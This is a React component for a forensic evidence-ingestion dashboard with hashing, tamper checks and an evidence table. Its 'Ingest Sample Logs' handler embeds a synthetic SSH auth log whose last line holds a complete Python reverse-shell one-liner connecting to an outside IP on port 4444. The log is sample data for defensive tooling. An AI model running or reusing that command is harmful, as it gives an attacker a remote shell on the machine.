import React, { useState, useEffect, useCallback, useRef } from 'react';
import { useParams } from 'react-router-dom';
import { useDropzone } from 'react-dropzone';
import {
  UploadCloud,
  FileCheck,
  ShieldCheck,
  ShieldAlert,
  Fingerprint,
  RefreshCw,
  Search,
  Filter,
  Eye,
  CheckCircle2,
  AlertTriangle,
  Copy,
  Terminal,
  Database,
  Globe,
  User,
  X,
  FileCode,
  Sparkles,
  Lock,
  Activity,
  FileUp,
} from 'lucide-react';
import RiskBadge from '../components/RiskBadge';
import { getEvidence, uploadEvidence, verifyEvidence, ingestLog, VerificationResult } from '../api/evidence';
import { Evidence } from '../types';
import toast from 'react-hot-toast';

export const EvidenceIngest: React.FC = () => {
  const { caseId = 'CASE-2024-089' } = useParams<{ caseId: string }>();

  const [evidenceList, setEvidenceList] = useState<Evidence[]>([]);
  const [loading, setLoading] = useState(false);
  const [selectedSource, setSelectedSource] = useState<string>('AUTH_LOG');
  const [uploadProgress, setUploadProgress] = useState<number | null>(null);
  const [recentUpload, setRecentUpload] = useState<Evidence | null>(null);
  const [verifyingId, setVerifyingId] = useState<string | null>(null);
  const [activeModalEvidence, setActiveModalEvidence] = useState<Evidence | null>(null);
  const [verificationModalResult, setVerificationModalResult] = useState<VerificationResult | null>(null);
  const [searchFilter, setSearchFilter] = useState('');
  const [sourceFilter, setSourceFilter] = useState('ALL');
  const [lastSyncTime, setLastSyncTime] = useState<Date>(new Date());

  const fetchEvidence = useCallback(async (isSilent = false) => {
    try {
      if (!isSilent) setLoading(true);
      const data = await getEvidence(caseId);
      setEvidenceList(data);
      setLastSyncTime(new Date());
    } catch {
      if (!isSilent) toast.error('Failed to load evidence');
    } finally {
      if (!isSilent) setLoading(false);
    }
  }, [caseId]);

  useEffect(() => {
    fetchEvidence(false);
  }, [fetchEvidence]);

  // Real-time polling every 3 seconds
  useEffect(() => {
    const interval = setInterval(() => {
      fetchEvidence(true);
    }, 3000);
    return () => clearInterval(interval);
  }, [fetchEvidence]);

  // Handle Drag & Drop Upload
  const onDrop = useCallback(
    async (acceptedFiles: File[]) => {
      if (acceptedFiles.length === 0) return;
      const file = acceptedFiles[0];

      setUploadProgress(15);
      const progressTimer = setInterval(() => {
        setUploadProgress((prev) => {
          if (!prev) return 15;
          if (prev >= 90) {
            clearInterval(progressTimer);
            return 90;
          }
          return prev + 25;
        });
      }, 200);

      try {
        const uploaded = await uploadEvidence(file, caseId, selectedSource);
        clearInterval(progressTimer);
        setUploadProgress(100);
        setTimeout(() => setUploadProgress(null), 1200);

        setRecentUpload(uploaded);
        setEvidenceList((prev) => [uploaded, ...prev]);

        toast.success(`Artifact '${file.name}' sealed with SHA-256 & Merkle DAG!`, {
          icon: '🛡️',
          style: {
            background: '#090508',
            color: '#e2e8f0',
            border: '1px solid #FF303A',
          },
        });
      } catch {
        clearInterval(progressTimer);
        setUploadProgress(null);
        toast.error('Upload failed');
      }
    },
    [caseId, selectedSource]
  );

  const { getRootProps, getInputProps, isDragActive } = useDropzone({
    onDrop,
    multiple: false,
  });

  // Verify Stored Record Integrity
  const handleVerify = async (id: string) => {
    try {
      setVerifyingId(id);
      const result = await verifyEvidence(id);
      setVerificationModalResult(result);

      // Update evidence in list immediately
      setEvidenceList((prev) =>
        prev.map((e) =>
          e.id === id
            ? { ...e, is_tampered: result.is_tampered, risk_score: result.is_tampered ? 1.0 : e.risk_score }
            : e
        )
      );

      if (result.is_tampered) {
        toast.error(`TAMPER DETECTED: Hash mismatch on evidence ${id}`, {
          icon: '⚠️',
          style: {
            background: '#090508',
            color: '#f87171',
            border: '1px solid #ef4444',
          },
        });
      } else {
        toast.success(`INTEGRITY VERIFIED: Merkle DAG & SHA-256 intact for ${id}`, {
          icon: '✅',
          style: {
            background: '#090508',
            color: '#34d399',
            border: '1px solid #10b981',
          },
        });
      }
    } catch {
      toast.error('Verification failed');
    } finally {
      setVerifyingId(null);
    }
  };

  // Audit Candidate File directly against an existing sealed record
  const handleVerifyCandidate = async (evidenceId: string, candidateFile: File) => {
    try {
      setVerifyingId(evidenceId);
      toast.loading(`Auditing '${candidateFile.name}' against sealed record ${evidenceId}...`, {
        id: `audit-${evidenceId}`,
      });

      const result = await verifyEvidence(evidenceId, candidateFile);
      setVerificationModalResult(result);

      // Update evidence in list
      setEvidenceList((prev) =>
        prev.map((e) =>
          e.id === evidenceId
            ? { ...e, is_tampered: result.is_tampered, risk_score: result.is_tampered ? 1.0 : e.risk_score }
            : e
        )
      );

      if (result.is_tampered) {
        toast.error(`TAMPER DETECTED: Candidate file diverges from sealed benchmark!`, {
          id: `audit-${evidenceId}`,
          icon: '⚠️',
        });
      } else {
        toast.success(`INTEGRITY VERIFIED: Candidate file matches sealed benchmark perfectly!`, {
          id: `audit-${evidenceId}`,
          icon: '✅',
        });
      }
    } catch {
      toast.error('Candidate file audit failed', { id: `audit-${evidenceId}` });
    } finally {
      setVerifyingId(null);
    }
  };

  // Ingest sample logs
  const handleIngestSample = async () => {
    toast.loading('Synthesizing high-entropy raw telemetry...', { id: 'sample-toast' });
    try {
      const sample = await ingestLog({
        case_id: caseId,
        source: 'AUTH_LOG',
        raw_log: `Oct 15 03:14:22 gateway sshd[3829]: Failed password for invalid user admin from 185.220.101.5 port 51204
Oct 15 03:14:26 gateway sshd[3830]: Accepted publickey for svc_backup from 185.220.101.5 port 51205 ssh2
Oct 15 03:15:01 gateway sudo: svc_backup : TTY=pts/0 ; COMMAND=/usr/bin/python3 -c "import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(('185.220.101.5',4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);p=subprocess.call(['/bin/sh','-i'])"`,
      });
      setEvidenceList((prev) => [sample, ...prev]);
      setRecentUpload(sample);
      toast.success('Sample forensics log ingested and indexed!', { id: 'sample-toast' });
    } catch {
      toast.error('Failed to ingest sample', { id: 'sample-toast' });
    }
  };

  const copyToClipboard = (text: string, label: string) => {
    navigator.clipboard.writeText(text);
    toast.success(`${label} copied!`, { icon: '📋' });
  };

  const filteredEvidence = evidenceList.filter((e) => {
    const matchesSearch =
      e.filename.toLowerCase().includes(searchFilter.toLowerCase()) ||
      e.sha256_hash.toLowerCase().includes(searchFilter.toLowerCase()) ||
      e.source.toLowerCase().includes(searchFilter.toLowerCase()) ||
      e.id.toLowerCase().includes(searchFilter.toLowerCase());

    const matchesSource = sourceFilter === 'ALL' || e.source === sourceFilter;
    return matchesSearch && matchesSource;
  });

  return (
    <div className="space-y-6">
      {/* Top Header & Fast Ingestion Banner */}
      <div className="flex flex-col sm:flex-row sm:items-center justify-between gap-4 rounded-2xl bg-gradient-to-r from-red-950/40 via-[#0a0507] to-black border border-red-950/80 p-5 shadow-[0_4px_25px_rgba(0,0,0,0.8)] backdrop-blur-xl">
        <div>
          <div className="flex items-center space-x-2.5">
            <span className="relative flex h-2 w-2">
              <span className="animate-ping absolute inline-flex h-full w-full rounded-full bg-emerald-400 opacity-75" />
              <span className="relative inline-flex rounded-full h-2 w-2 bg-emerald-500" />
            </span>
            <span className="font-mono text-xs uppercase tracking-wider text-emerald-400 font-bold flex items-center space-x-1.5">
              <Activity size={13} className="text-emerald-400" />
              <span>Real-Time Chain-of-Custody Active</span>
            </span>
            <span className="text-slate-600 font-mono text-xs">•</span>
            <span className="text-[11px] font-mono text-slate-400">
              Live Sync: {lastSyncTime.toLocaleTimeString()}
            </span>
          </div>

          <h2 className="text-xl sm:text-2xl font-black text-white mt-1 tracking-tight font-sans">
            Evidence Locker & Cryptographic Ingestion
          </h2>
          <p className="text-xs sm:text-sm text-slate-400">
            Immutable SHA-256 benchmark calculation, Merkle DAG tree sealing, and real-time tamper detection.
          </p>
        </div>

        <div className="flex items-center space-x-3">
          <button
            onClick={handleIngestSample}
            className="flex items-center space-x-2 rounded-xl bg-gradient-to-r from-red-700 via-red-600 to-red-800 hover:from-red-600 hover:to-red-700 border border-red-500/50 px-4 py-2 text-xs font-semibold text-white transition shadow-lg shadow-red-600/30 cursor-pointer font-mono"
          >
            <Sparkles size={14} className="text-red-200 animate-pulse" />
            <span>Ingest Sample Logs</span>
          </button>

          <button
            onClick={() => fetchEvidence(false)}
            className="flex items-center space-x-1.5 rounded-xl border border-red-950/80 bg-black/80 px-3.5 py-2 text-xs font-semibold text-slate-300 hover:bg-red-950/40 hover:text-white transition cursor-pointer font-mono"
          >
            <RefreshCw size={14} className={loading ? 'animate-spin text-red-400' : 'text-slate-400'} />
            <span>Sync Live</span>
          </button>
        </div>
      </div>

      {/* Upload & Ingestion Zone */}
      <div className="grid grid-cols-1 gap-6 lg:grid-cols-12">
        {/* Dropzone & Source selector (7 cols) */}
        <div className="rounded-2xl bg-[#090508]/85 border border-red-950/80 p-5 lg:col-span-7 space-y-4 backdrop-blur-xl shadow-[0_10px_35px_rgba(0,0,0,0.7)]">
          <div className="flex flex-col sm:flex-row sm:items-center justify-between gap-3">
            <label className="text-xs font-semibold uppercase tracking-wider text-slate-300 flex items-center space-x-1.5 font-mono">
              <span className="w-1.5 h-1.5 rounded-full bg-red-500" />
              <span>Artifact Source Categorization</span>
            </label>

            <select
              value={selectedSource}
              onChange={(e) => setSelectedSource(e.target.value)}
              className="rounded-xl bg-black border border-red-950 px-3 py-1.5 text-xs text-red-300 font-mono focus:border-red-500 focus:outline-none"
            >
              <option value="AUTH_LOG">AUTH_LOG (Linux / PAM / SSH)</option>
              <option value="ENDPOINT">ENDPOINT (Sysmon / EDR / Registry)</option>
              <option value="NETWORK">NETWORK (PCAP / Suricata / Zeek)</option>
              <option value="CLOUD_AUDIT">CLOUD_AUDIT (AWS CloudTrail / Azure Activity)</option>
              <option value="MEMORY_DUMP">MEMORY_DUMP (Volatility / LSASS Raw)</option>
            </select>
          </div>

          {/* Drag & Drop Area */}
          <div
            {...getRootProps()}
            className={`relative flex flex-col items-center justify-center rounded-2xl border-2 border-dashed p-8 text-center transition-all cursor-pointer ${
              isDragActive
                ? 'border-red-500 bg-red-950/30 scale-[0.99] shadow-[0_0_25px_rgba(255,48,58,0.3)]'
                : 'border-red-950/80 bg-black/60 hover:border-red-500/50 hover:bg-red-950/15'
            }`}
          >
            <input {...getInputProps()} />

            <div className="rounded-full bg-red-950/60 p-4 text-red-400 mb-3 border border-red-800/60 shadow-[0_0_20px_rgba(255,48,58,0.25)]">
              <UploadCloud size={32} className={isDragActive ? 'animate-bounce text-red-300' : ''} />
            </div>

            <p className="text-sm font-bold text-white font-mono">
              {isDragActive
                ? 'Drop the forensic artifact here for hashing & Merkle sealing...'
                : 'Drag & Drop Forensic Logs, PCAPs, or Memory Dumps here'}
            </p>
            <p className="mt-1 text-xs text-slate-400">
              Supports .log, .raw, .pcap, .evtx, .json, .csv, and compressed forensic archives
            </p>
            <span className="mt-3 inline-flex items-center rounded-lg bg-red-950/40 px-3 py-1 font-mono text-[11px] text-red-300 border border-red-900/60 shadow-sm">
              RFC 6962 Merkle DAG Root & SHA-256 Calculation Active
            </span>
          </div>

          {/* Progress Bar */}
          {uploadProgress !== null && (
            <div className="space-y-1.5 animate-in fade-in">
              <div className="flex justify-between text-xs font-mono">
                <span className="text-red-400">Computing SHA-256 & Merkle DAG Leaves...</span>
                <span className="text-slate-300">{uploadProgress}%</span>
              </div>
              <div className="h-2 w-full overflow-hidden rounded-full bg-black border border-red-950">
                <div
                  className="h-full bg-gradient-to-r from-[#FF303A] via-[#B5121B] to-[#7A0B12] transition-all duration-200"
                  style={{ width: `${uploadProgress}%` }}
                />
              </div>
            </div>
          )}
        </div>

        {/* Recently Ingested Artifact Summary Card (5 cols) */}
        <div className="rounded-2xl bg-[#090508]/85 border border-red-950/80 p-5 lg:col-span-5 flex flex-col justify-between backdrop-blur-xl shadow-[0_10px_35px_rgba(0,0,0,0.7)]">
          <div>
            <div className="flex items-center justify-between pb-3 border-b border-red-950">
              <h3 className="text-sm font-bold uppercase tracking-wider text-white flex items-center space-x-2 font-mono">
                <Fingerprint size={16} className="text-red-400" />
                <span>Last Processed Artifact</span>
              </h3>
              {recentUpload && <RiskBadge score={recentUpload.risk_score} size="sm" />}
            </div>

            {recentUpload ? (
              <div className="mt-3 space-y-3 font-mono">
                <div>
                  <span className="text-[10px] uppercase font-semibold text-slate-500">Filename</span>
                  <p className="font-mono text-xs font-bold text-white truncate">{recentUpload.filename}</p>
                </div>

                <div className="rounded-xl bg-black/90 p-3 border border-red-950">
                  <div className="flex items-center justify-between text-[11px] text-slate-400 mb-1">
                    <span className="font-mono text-red-400">SEALED SHA-256 HASH</span>
                    <button
                      onClick={() => copyToClipboard(recentUpload.sha256_hash, 'Hash')}
                      className="text-red-400 hover:text-red-300 flex items-center space-x-1 cursor-pointer"
                    >
                      <Copy size={11} />
                      <span>Copy</span>
                    </button>
                  </div>
                  <p className="font-mono text-[11px] text-slate-200 break-all bg-[#050203] p-2 rounded border border-red-950/60">
                    {recentUpload.sha256_hash}
                  </p>
                </div>

                <div>
                  <span className="text-[10px] uppercase font-semibold text-slate-500">NLP Extracted Entities</span>
                  <div className="mt-1 flex flex-wrap gap-1.5">
                    {(recentUpload.nlp_entities?.ips || []).map((ip, i) => (
                      <span key={i} className="rounded bg-red-950/60 border border-red-800/50 px-2 py-0.5 text-[10px] font-mono text-red-300">
                        IP: {ip}
                      </span>
                    ))}
                    {(recentUpload.nlp_entities?.users || []).map((user, i) => (
                      <span key={i} className="rounded bg-black border border-white/[0.1] px-2 py-0.5 text-[10px] font-mono text-slate-300">
                        User: {user}
                      </span>
                    ))}
                  </div>
                </div>
              </div>
            ) : (
              <div className="mt-8 text-center text-slate-500 font-mono">
                <FileCode size={36} className="mx-auto mb-2 opacity-40 text-red-500/50" />
                <p className="text-xs text-slate-400">No new uploads during this session.</p>
                <p className="text-[11px] text-slate-600 mt-1">
                  Upload an artifact above or click "Ingest Sample Logs"
                </p>
              </div>
            )}
          </div>

          <div className="mt-4 pt-3 border-t border-red-950 flex items-center justify-between text-xs text-slate-400 font-mono">
            <span>Tamper Detection</span>
            <span className="text-emerald-400 font-medium flex items-center space-x-1">
              <CheckCircle2 size={12} />
              <span>Real-Time Merkle Engine Active</span>
            </span>
          </div>
        </div>
      </div>

      {/* Evidence Table */}
      <div className="rounded-2xl bg-[#090508]/85 border border-red-950/80 p-5 backdrop-blur-xl shadow-[0_10px_35px_rgba(0,0,0,0.7)]">
        <div className="flex flex-col md:flex-row md:items-center justify-between gap-4 pb-4 border-b border-red-950">
          <div>
            <h3 className="text-base font-bold text-white font-mono flex items-center space-x-2">
              <span>Case Evidence Repository ({filteredEvidence.length})</span>
            </h3>
            <p className="text-xs text-slate-400">
              Cryptographically verified evidence items for investigation dossier #{caseId}
            </p>
          </div>

          {/* Filters & Search */}
          <div className="flex flex-wrap items-center gap-2.5">
            <div className="relative">
              <Search size={14} className="absolute left-3 top-2.5 text-slate-500" />
              <input
                type="text"
                placeholder="Search hash, name, IOC..."
                value={searchFilter}
                onChange={(e) => setSearchFilter(e.target.value)}
                className="w-44 sm:w-60 rounded-xl bg-black border border-red-950 pl-9 pr-3 py-1.5 text-xs text-white placeholder-slate-500 focus:border-red-500 focus:outline-none font-mono"
              />
            </div>

            <select
              value={sourceFilter}
              onChange={(e) => setSourceFilter(e.target.value)}
              className="rounded-xl bg-black border border-red-950 px-3 py-1.5 text-xs text-slate-300 focus:border-red-500 focus:outline-none font-mono"
            >
              <option value="ALL">All Sources</option>
              <option value="AUTH_LOG">AUTH_LOG</option>
              <option value="ENDPOINT">ENDPOINT</option>
              <option value="NETWORK">NETWORK</option>
              <option value="CLOUD_AUDIT">CLOUD_AUDIT</option>
              <option value="MEMORY_DUMP">MEMORY_DUMP</option>
            </select>
          </div>
        </div>

        {/* Table Content */}
        <div className="mt-4 overflow-x-auto">
          <table className="w-full text-left text-xs font-mono">
            <thead>
              <tr className="border-b border-red-950 text-slate-500 uppercase tracking-wider text-[11px]">
                <th className="pb-3 font-semibold">Evidence ID</th>
                <th className="pb-3 font-semibold">Filename & Source</th>
                <th className="pb-3 font-semibold">Sealed SHA-256 Hash</th>
                <th className="pb-3 font-semibold">Integrity Status</th>
                <th className="pb-3 font-semibold">Risk Score</th>
                <th className="pb-3 font-semibold">NLP Entities</th>
                <th className="pb-3 font-semibold text-right">Integrity Audit Actions</th>
              </tr>
            </thead>
            <tbody className="divide-y divide-red-950/40">
              {filteredEvidence.map((ev) => (
                <tr
                  key={ev.id}
                  className={`hover:bg-red-950/20 transition ${
                    ev.is_tampered ? 'bg-red-950/25' : ''
                  }`}
                >
                  <td className="py-3.5 font-mono font-bold text-red-400">
                    {ev.id.length > 14 ? ev.id.substring(0, 14) + '...' : ev.id}
                  </td>

                  <td className="py-3.5 pr-4">
                    <p className="font-semibold text-white font-mono truncate max-w-[180px]" title={ev.filename}>
                      {ev.filename}
                    </p>
                    <span className="inline-block mt-0.5 rounded bg-black px-1.5 py-0.2 font-mono text-[10px] text-slate-400 border border-red-950">
                      {ev.source}
                    </span>
                  </td>

                  <td className="py-3.5 font-mono text-[11px] text-slate-300">
                    <div className="flex items-center space-x-1.5">
                      <span className="truncate max-w-[120px]" title={ev.sha256_hash}>
                        {ev.sha256_hash.substring(0, 10)}...{ev.sha256_hash.substring(ev.sha256_hash.length - 8)}
                      </span>
                      <button
                        onClick={() => copyToClipboard(ev.sha256_hash, 'Hash')}
                        className="text-slate-500 hover:text-red-400 p-0.5 cursor-pointer"
                        title="Copy Hash"
                      >
                        <Copy size={12} />
                      </button>
                    </div>
                  </td>

                  <td className="py-3.5">
                    {ev.is_tampered ? (
                      <span className="inline-flex items-center space-x-1 rounded-full bg-red-950/80 border border-red-500/60 px-2 py-0.5 text-[10px] font-bold text-red-300">
                        <ShieldAlert size={12} className="animate-pulse text-red-400" />
                        <span>TAMPER DETECTED</span>
                      </span>
                    ) : (
                      <span className="inline-flex items-center space-x-1 rounded-full bg-emerald-950/80 border border-emerald-500/50 px-2 py-0.5 text-[10px] font-bold text-emerald-400">
                        <ShieldCheck size={12} />
                        <span>INTEGRITY VERIFIED</span>
                      </span>
                    )}
                  </td>

                  <td className="py-3.5">
                    <RiskBadge score={ev.risk_score} size="sm" />
                  </td>

                  <td className="py-3.5">
                    <div className="flex flex-wrap gap-1 max-w-[180px]">
                      {(ev.nlp_entities?.ips || []).slice(0, 2).map((ip, i) => (
                        <span key={i} className="rounded bg-red-950/60 border border-red-900/50 px-1.5 py-0.2 text-[10px] font-mono text-red-300">
                          {ip}
                        </span>
                      ))}
                      {(ev.nlp_entities?.users || []).slice(0, 1).map((user, i) => (
                        <span key={i} className="rounded bg-black border border-white/[0.1] px-1.5 py-0.2 text-[10px] font-mono text-slate-300">
                          {user}
                        </span>
                      ))}
                    </div>
                  </td>

                  <td className="py-3.5 text-right">
                    <div className="flex items-center justify-end space-x-2">
                      {/* Verify Stored Record */}
                      <button
                        onClick={() => handleVerify(ev.id)}
                        disabled={verifyingId === ev.id}
                        className="rounded-lg bg-black hover:bg-red-950 border border-red-950 hover:border-red-600/50 px-2.5 py-1 text-xs text-slate-200 transition cursor-pointer font-mono"
                        title="Re-verify stored evidence bytes against original sealed hash"
                      >
                        {verifyingId === ev.id ? 'Auditing...' : 'Verify'}
                      </button>

                      {/* Audit Candidate File Directly Against This Sealed Record */}
                      <input
                        type="file"
                        id={`audit-file-input-${ev.id}`}
                        className="hidden"
                        onChange={(e) => {
                          if (e.target.files && e.target.files[0]) {
                            handleVerifyCandidate(ev.id, e.target.files[0]);
                            e.target.value = '';
                          }
                        }}
                      />
                      <label
                        htmlFor={`audit-file-input-${ev.id}`}
                        className="inline-flex items-center space-x-1 rounded-lg bg-red-950/40 hover:bg-red-900/60 border border-red-800/60 px-2 py-1 text-xs text-red-300 hover:text-white transition cursor-pointer font-mono"
                        title="Select modified/candidate file to test against this sealed record"
                      >
                        <FileUp size={11} />
                        <span>Audit File</span>
                      </label>

                      {/* Inspect details */}
                      <button
                        onClick={() => setActiveModalEvidence(ev)}
                        className="rounded-lg bg-red-950/50 hover:bg-red-900/60 border border-red-600/50 px-2 py-1 text-xs text-red-200 hover:text-white transition shadow-[0_0_12px_rgba(255,48,58,0.2)] cursor-pointer font-mono"
                      >
                        Inspect
                      </button>
                    </div>
                  </td>
                </tr>
              ))}
            </tbody>
          </table>
        </div>
      </div>

      {/* Raw Content Inspection Modal */}
      {activeModalEvidence && (
        <div className="fixed inset-0 z-50 flex items-center justify-center p-4 bg-black/80 backdrop-blur-sm animate-in fade-in">
          <div className="relative w-full max-w-3xl rounded-2xl border border-red-900/70 bg-[#090508] p-6 shadow-2xl backdrop-blur-2xl">
            <div className="flex items-center justify-between border-b border-red-950 pb-4">
              <div>
                <span className="font-mono text-xs text-red-400 font-bold">{activeModalEvidence.id}</span>
                <h3 className="text-lg font-bold text-white font-mono">{activeModalEvidence.filename}</h3>
              </div>
              <button
                onClick={() => setActiveModalEvidence(null)}
                className="rounded-lg p-1.5 text-slate-400 hover:bg-red-950 hover:text-white cursor-pointer"
              >
                <X size={18} />
              </button>
            </div>

            <div className="mt-4 space-y-4">
              <div className="grid grid-cols-2 gap-3 text-xs font-mono">
                <div className="rounded-xl bg-black p-3 border border-red-950">
                  <span className="text-slate-400 font-mono">ORIGINAL SEALED SHA-256</span>
                  <p className="font-mono text-[11px] text-red-300 break-all mt-1">
                    {activeModalEvidence.sha256_hash}
                  </p>
                </div>
                <div className="rounded-xl bg-black p-3 border border-red-950">
                  <span className="text-slate-400 font-mono">INTEGRITY STATUS</span>
                  <div className="mt-1 flex items-center space-x-2">
                    {activeModalEvidence.is_tampered ? (
                      <span className="text-red-400 font-bold flex items-center space-x-1">
                        <AlertTriangle size={14} />
                        <span>TAMPER DETECTED — INTEGRITY FAILED</span>
                      </span>
                    ) : (
                      <span className="text-emerald-400 font-bold flex items-center space-x-1">
                        <CheckCircle2 size={14} />
                        <span>INTEGRITY VERIFIED — Chain-of-Custody Intact</span>
                      </span>
                    )}
                  </div>
                </div>
              </div>

              <div>
                <span className="text-xs font-semibold uppercase tracking-wider text-slate-400 mb-1.5 block font-mono">
                  Forensic Raw Content Snapshot
                </span>
                <div className="rounded-xl bg-black/80 p-4 border border-red-950 font-mono text-xs text-slate-200 whitespace-pre-wrap leading-relaxed max-h-72 overflow-y-auto">
                  {activeModalEvidence.content_preview || 'No raw content snapshot available.'}
                </div>
              </div>
            </div>

            <div className="mt-6 flex justify-end border-t border-red-950 pt-4">
              <button
                onClick={() => setActiveModalEvidence(null)}
                className="rounded-xl bg-red-950/60 hover:bg-red-900 border border-red-600/60 px-4 py-2 text-xs font-semibold text-white transition cursor-pointer font-mono"
              >
                Close Inspector
              </button>
            </div>
          </div>
        </div>
      )}

      {/* Verification Details Modal */}
      {verificationModalResult && (
        <div className="fixed inset-0 z-50 flex items-center justify-center p-4 bg-black/80 backdrop-blur-sm animate-in fade-in">
          <div className="relative w-full max-w-lg rounded-2xl border border-red-900/70 bg-[#090508] p-6 shadow-2xl backdrop-blur-2xl">
            <div className="flex items-center justify-between border-b border-red-950 pb-4">
              <div className="flex items-center space-x-2">
                {verificationModalResult.is_tampered ? (
                  <ShieldAlert size={22} className="text-red-400 animate-pulse" />
                ) : (
                  <ShieldCheck size={22} className="text-emerald-400" />
                )}
                <h3 className="text-lg font-bold text-white font-mono">
                  Cryptographic Integrity Verification
                </h3>
              </div>
              <button
                onClick={() => setVerificationModalResult(null)}
                className="rounded-lg p-1.5 text-slate-400 hover:bg-red-950 hover:text-white cursor-pointer"
              >
                <X size={18} />
              </button>
            </div>

            <div className="mt-4 space-y-3 text-xs font-mono">
              <div
                className={`p-3.5 rounded-xl border ${
                  verificationModalResult.is_tampered
                    ? 'bg-red-950/70 border-red-500/80 text-red-200'
                    : 'bg-emerald-950/50 border-emerald-500/50 text-emerald-200'
                }`}
              >
                <div className="flex items-center space-x-2">
                  {verificationModalResult.is_tampered ? (
                    <AlertTriangle size={18} className="text-red-400 shrink-0" />
                  ) : (
                    <CheckCircle2 size={18} className="text-emerald-400 shrink-0" />
                  )}
                  <p className="font-extrabold text-xs uppercase tracking-wide">
                    {verificationModalResult.is_tampered
                      ? 'TAMPER DETECTED — INTEGRITY FAILED'
                      : 'INTEGRITY VERIFIED — CHAIN-OF-CUSTODY INTACT'}
                  </p>
                </div>
                {verificationModalResult.tamper_details && (
                  <p className="mt-2 text-slate-300 text-[11px] leading-relaxed whitespace-pre-wrap bg-black/50 p-2 rounded border border-red-900/40">
                    {verificationModalResult.tamper_details}
                  </p>
                )}
              </div>

              <div className="space-y-1">
                <span className="text-slate-400 font-mono text-[11px]">Computed Candidate Live Hash:</span>
                <p className="font-mono text-[11px] text-white bg-black p-2 rounded border border-red-950 break-all">
                  {verificationModalResult.computed_hash}
                </p>
              </div>

              <div className="space-y-1">
                <span className="text-slate-400 font-mono text-[11px]">Original Sealed Ledger Hash:</span>
                <p className="font-mono text-[11px] text-red-400 bg-black p-2 rounded border border-red-950 break-all font-bold">
                  {verificationModalResult.stored_hash}
                </p>
              </div>

              <div className="pt-2">
                <span className="text-slate-400 font-mono text-[11px]">Cryptographic Seal & Merkle Proof:</span>
                <p className="font-mono text-[11px] text-slate-300 bg-[#050203] p-2 rounded border border-red-950/50">
                  {verificationModalResult.cryptographic_chain}
                </p>
              </div>
            </div>

            <div className="mt-6 flex justify-end border-t border-red-950 pt-4">
              <button
                onClick={() => setVerificationModalResult(null)}
                className="rounded-xl bg-gradient-to-r from-red-700 to-red-600 hover:from-red-600 hover:to-red-500 px-5 py-2 text-xs font-semibold text-white transition cursor-pointer font-mono shadow-lg shadow-red-600/30"
              >
                Close Audit Report
              </button>
            </div>
          </div>
        </div>
      )}
    </div>
  );
};

export default EvidenceIngest;
